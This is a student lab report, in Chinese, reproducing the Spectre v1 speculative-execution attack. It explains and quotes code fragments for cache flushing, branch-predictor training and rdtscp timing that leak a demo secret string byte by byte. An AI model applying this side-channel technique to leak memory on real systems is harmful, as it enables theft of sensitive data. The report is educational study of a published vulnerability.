# 实验五 Spectre攻击实验报告
周轻扬 2022012166 计24
## 一、实验目的
本实验旨在复现Spectre漏洞（参考论文：<https://ieeexplore.ieee.org/abstract/document/8835233>，具体代码实现参考了论文中的源代码，<https://github.com/crozone/SpectrePoC/blob/master/spectre.c>），通过分支预测和缓存侧信道技术，窃取出了内存中的机密信息，符合实验要求。

## 二、实验步骤
实验思路：利用Spectre漏洞，通过分支预测和缓存侧信道技术，越界读取本不允许访问的内存（如 secret 字符串），并通过测量缓存访问时间间接泄露这些敏感数据。
### 1. **实验环境配置** 
- 编译选项：`gcc -std=c99 -O0 -o spectre main.c`
- 依赖库：标准C库，x86intrin.h（Intel内联函数）
- 操作系统：Windows 10
- 硬件要求：支持分支预测和缓存层次结构的现代CPU
- CPU架构：支持乱序执行的x86_64处理器（Intel/AMD）

### 2. **具体步骤解释**
#### 2.1 定义数据结构
* **攻击目标数据**：`char secret[] = "The Magic Words are SqueamishOssifrage.";`：秘密信息，位于合法数组 `arr` 的后方，攻击者试图越界访问并读取。
* **缓存探针通道**：`uint8_t channel[256 * 512];`：构建一个“观测通道”，通过缓存访问时间推断是否访问过特定字节。
* **模拟 victim 函数**：`victim_func(size_t idx)`：模拟一个含有边界检查但会被“投机执行”绕过的函数。

#### 2.2 定义参数与常量

```c
#define CACHE_LINE_SIZE 512
#define TRAIN_LOOP 30
#define ATTEMPT_LOOP 1000
#define THRESHOLD 80
```

这些宏定义用于配置攻击行为，如：投机训练次数、攻击尝试次数、缓存命中时间阈值等。

#### 2.3 具体攻击逻辑
  1. **初始化环境**

  ```c
  for (int i = 0; i < sizeof(channel); i++) channel[i] = 1;
  ```

  将 `channel` 通道填充为非零，确保其在内存中有实际分配（防止被编译器优化为无效访问）。

  2. **计算泄露起始地址**

  ```c
  size_t offset = (size_t)(secret - (char *)arr);
  ```

  通过指针差计算 `secret` 与合法数组 `arr` 之间的偏移，即为即将伪装为合法索引进行投机访问的非法地址。

  3. **多轮训练与攻击**
  调用 `spectre_leak()` 实现实际的秘密读取过程，包含以下关键环节：
     1.  **清除缓存通道**
     ```c
     void flush_side_channel() {
         for (int i = 0; i < 256; i++) {
             _mm_clflush(&channel[i * CACHE_LINE_SIZE]);
         }
         _mm_clflush(&arr_limit);
     }
     ```

     使用 `_mm_clflush` 指令将所有 `channel[i]` 清除出缓存，确保之后访问是否命中缓存可以作为“信号”。

     2. **分支预测训练与投机执行**

     ```c
     for (int j = TRAIN_LOOP - 1; j >= 0; j--) {
         _mm_clflush(&arr_limit);  // 强迫重新加载 arr_limit，增强投机窗口
         ...
         x = ((j % 6) - 1) & ~0xFFFF;
         x = (x | (x >> 16));
         x = train_idx ^ (x & (malicious_idx ^ train_idx));
         victim_func(x);  // 实际执行越界访问
     }
     ```

     * 该段代码通过 `x` 的位运算构造出一个看似合法但实际值为 `malicious_idx` 的索引。
     * 利用分支预测器将 `if (idx < arr_limit)` 错误预测为真，导致越界访问 `arr[malicious_idx]` 被“悄悄”执行。
     * 该访问将 secret\[i] 的值用作索引访问 `channel[secret[i] * 512]`，从而影响缓存状态。
     3. **利用时间测量恢复数据**
     ```c
     for (int i = 0; i < 256; i++) {
         int mix = (i * 149 + 37) & 255;
         volatile uint8_t *addr = &channel[mix * CACHE_LINE_SIZE];
         uint64_t t1 = __rdtscp(&temp);
         prevent_opt = *addr;
         uint64_t t2 = __rdtscp(&temp) - t1;
         if (t2 <= THRESHOLD && mix != arr[tries % arr_limit]) {
             timing[mix]++;
         }
     }
     ```

     * 使用 `__rdtscp` 高精度计时器，测量访问每个 `channel[i * 512]` 的耗时。
     * 若某个位置被访问过（即之前 secret 的值），其访问时间会明显更短。
     * 利用这一时间差判断出当前字节 secret\[i] 的值。
     4. **结果分析与输出**
     ```c
     int best = 0;
     for (int i = 1; i < 256; i++) {
         if (timing[i] > timing[best]) best = i;
     }
     *leak = (uint8_t)best;
     *hit_score = timing[best];
     ```

     * 找出命中次数最多的字节位置，作为当前泄露的字节。
     * 输出泄露值及置信得分。


#### 2.4 完整泄露过程（主函数）

```c
for (int i = 0; i < secret_len; i++) {
    uint8_t value;
    int score;
    spectre_leak(offset + i, &value, &score);
    printf("Leak[%02d]: 0x%02x ('%c') | score=%d\n", i, value, ..., score);
}
```

* 主循环中不断调用 `spectre_leak()`，逐字节泄露 secret\[] 内容。
* 控制台打印每个字符的泄露结果及置信度得分。


### 3. **实验流程总结**

1. **准备内存布局**：让secret和arr物理上相邻，便于越界读取。
2. **多次训练分支预测器**：让CPU习惯于合法访问，最后一轮突然越界。
3. **越界访问secret**：利用分支预测漏洞，把secret内容带进缓存。
4. **测量缓存访问时间**：通过侧信道分析，判断secret的内容。
5. **逐字节泄露secret**：循环上述过程，直到secret全部泄露。

## 三、实验结果
程序运行后，终端逐字节输出secret内容，证明攻击成功。
![alt text](image.png)
![alt text](image-1.png)

## 四、影响因素分析
1. CPU微架构：不同CPU的分支预测器实现差异会影响攻击成功率
2. 编译器优化：优化级别和编译器版本可能影响投机执行窗口大小
3. 系统负载：后台进程和系统调度可能干扰时间测量精度
4. 缓存配置：CPU缓存大小和替换策略影响侧信道攻击的准确性